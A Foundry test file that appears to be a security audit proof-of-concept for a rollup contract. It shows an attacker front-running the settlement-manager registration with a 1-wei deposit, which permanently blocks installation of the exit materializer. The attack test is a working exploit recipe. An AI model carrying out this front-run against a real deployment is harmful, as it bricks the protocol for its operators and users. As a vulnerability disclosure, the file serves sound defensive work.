// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {IntmaxRollup} from "../src/IntmaxRollup.sol";
import {BlobKZGVerifierExt} from "../src/BlobKZGVerifier.sol";
import {CloseFundingMaterializer} from "../src/CloseFundingMaterializer.sol";
import {
    ChannelSettlementManager,
    IChannelRegistry,
    IChannelSettlementVerifier
} from "../src/ChannelSettlementManager.sol";
import {ChannelSettlementVerifier} from "../src/ChannelSettlementVerifier.sol";
import {IPinnedMleVerifierV2} from "../src/IPinnedMleVerifierV2.sol";
import {PinnedMleVerifierV2} from "@mle/PinnedMleVerifierV2.sol";
import {FixtureLib} from "../script/FixtureLib.sol";

/// @notice Zero-mock PoC demonstrating that any unprivileged attacker can front-run
///         `IntmaxRollup.registerSettlementManager()` with a 1-wei `deposit()`
///         to permanently brick exit-materializer installation on a newly deployed rollup.
contract L1DepositFrontrunBricksMaterializerTest is Test {
    address internal deployer = makeAddr("deployer");
    address internal attacker = makeAddr("attacker");
    address internal treasury = makeAddr("treasury");

    IntmaxRollup internal rollup;
    CloseFundingMaterializer internal materializer;
    ChannelSettlementVerifier internal settlementVerifier;
    ChannelSettlementManager internal manager;

    function _deployAdapter(string memory relPath) internal returns (IPinnedMleVerifierV2) {
        string memory json = vm.readFile(string.concat(vm.projectRoot(), "/test/data/", relPath));
        (, PinnedMleVerifierV2 adapter) = FixtureLib.deployPinnedMleV2(json);
        return IPinnedMleVerifierV2(address(adapter));
    }

    function setUp() public {
        vm.deal(attacker, 1 ether);

        vm.startPrank(deployer);
        IPinnedMleVerifierV2 validityV = _deployAdapter("mle_fixture_config.json");
        IPinnedMleVerifierV2 withdrawV = _deployAdapter("withdrawal_mle_config.json");
        IPinnedMleVerifierV2 backingV = _deployAdapter("close_asset_backing_mle_config.json");
        IPinnedMleVerifierV2 lateInV = _deployAdapter("post_close_claim_mle_config.json");
        IPinnedMleVerifierV2 lateDepV = _deployAdapter("withdrawal_claim_mle_config.json");

        IPinnedMleVerifierV2 closeV = _deployAdapter("close_intent_mle_config.json");
        IPinnedMleVerifierV2 wClaimV = _deployAdapter("withdrawal_claim_mle_config.json");
        IPinnedMleVerifierV2 pcClaimV = _deployAdapter("post_close_claim_mle_config.json");
        IPinnedMleVerifierV2 cancelV = _deployAdapter("cancel_close_mle_config.json");

        // Tx 1: Deploy unmodified IntmaxRollup (matches Deploy / DeployWalletSettlement multi-tx flow).
        bytes32 genesis = vm.parseJsonBytes32(FixtureLib.loadBlock(), ".genesis_state_root");
        rollup = new IntmaxRollup(treasury, validityV, withdrawV, genesis, 1 ether, 0.1 ether);
        rollup.setKzgVerifier(new BlobKZGVerifierExt());

        // Tx 2: Deploy unmodified CloseFundingMaterializer pinning `rollup`.
        materializer = new CloseFundingMaterializer(rollup, backingV, lateInV, lateDepV);

        // Tx 3: Deploy unmodified ChannelSettlementVerifier + register channel 1.
        settlementVerifier = new ChannelSettlementVerifier(closeV, wClaimV, pcClaimV, cancelV);

        bytes32[] memory pkGs = new bytes32[](2);
        pkGs[0] = bytes32(uint256(1));
        pkGs[1] = bytes32(uint256(2));
        bytes32[] memory pkBs = new bytes32[](2);
        pkBs[0] = bytes32(uint256(3));
        pkBs[1] = bytes32(uint256(4));
        bytes32[] memory regevs = new bytes32[](2);
        regevs[0] = bytes32(uint256(5));
        regevs[1] = bytes32(uint256(6));
        address[] memory recips = new address[](2);
        recips[0] = makeAddr("member0");
        recips[1] = makeAddr("member1");
        rollup.registerChannel(1, 0, 0, pkGs, pkBs, regevs, recips);

        // Tx 4: Deploy unmodified ChannelSettlementManager pointing at `materializer` and `rollup`.
        ChannelSettlementManager.MemberBinding[] memory bindings =
            new ChannelSettlementManager.MemberBinding[](2);
        bindings[0] = ChannelSettlementManager.MemberBinding({pkG: pkGs[0], recipient: recips[0]});
        bindings[1] = ChannelSettlementManager.MemberBinding({pkG: pkGs[1], recipient: recips[1]});

        manager = new ChannelSettlementManager(
            bytes4(uint32(1)),
            0,
            pkGs[0],
            0,
            bytes32(uint256(1)),
            1 days,
            0.1 ether,
            0,
            IChannelSettlementVerifier(address(settlementVerifier)),
            IChannelRegistry(address(rollup)),
            address(materializer),
            bindings
        );
        vm.stopPrank();
    }

    /// @dev Baseline: without the front-run, `registerSettlementManager` installs the materializer.
    function test_baseline_registerSettlementManagerSucceeds() public {
        vm.prank(deployer);
        rollup.registerSettlementManager(address(manager));

        assertEq(rollup.channelExitMaterializer(), address(materializer));
        assertEq(materializer.managerOfChannel(1), address(manager));
    }

    /// @dev Attack: an unprivileged attacker calls `deposit{value: 1 wei}` to an unspendable
    ///      recipient `bytes32(0)` before `registerSettlementManager` lands.
    ///      `totalEscrowed` becomes 1 permanently, and `registerSettlementManager` reverts forever
    ///      with `InvalidChannelExitManager()`, bricking the rollup deployment.
    function test_attack_oneWeiDepositFrontrunBricksMaterializerInstallation() public {
        // Attacker front-runs `registerSettlementManager` with a 1-wei deposit to bytes32(0).
        vm.prank(attacker);
        rollup.deposit{value: 1}(bytes32(0), 0, 1, bytes32(0));

        assertEq(rollup.totalEscrowed(), 1);
        assertEq(rollup.channelExitMaterializer(), address(0));

        // Deployer's `registerSettlementManager` now permanently reverts.
        vm.prank(deployer);
        vm.expectRevert(IntmaxRollup.InvalidChannelExitManager.selector);
        rollup.registerSettlementManager(address(manager));

        // Materializer remains permanently uninstalled; no real channel manager can ever bind.
        assertEq(rollup.channelExitMaterializer(), address(0));
    }
}
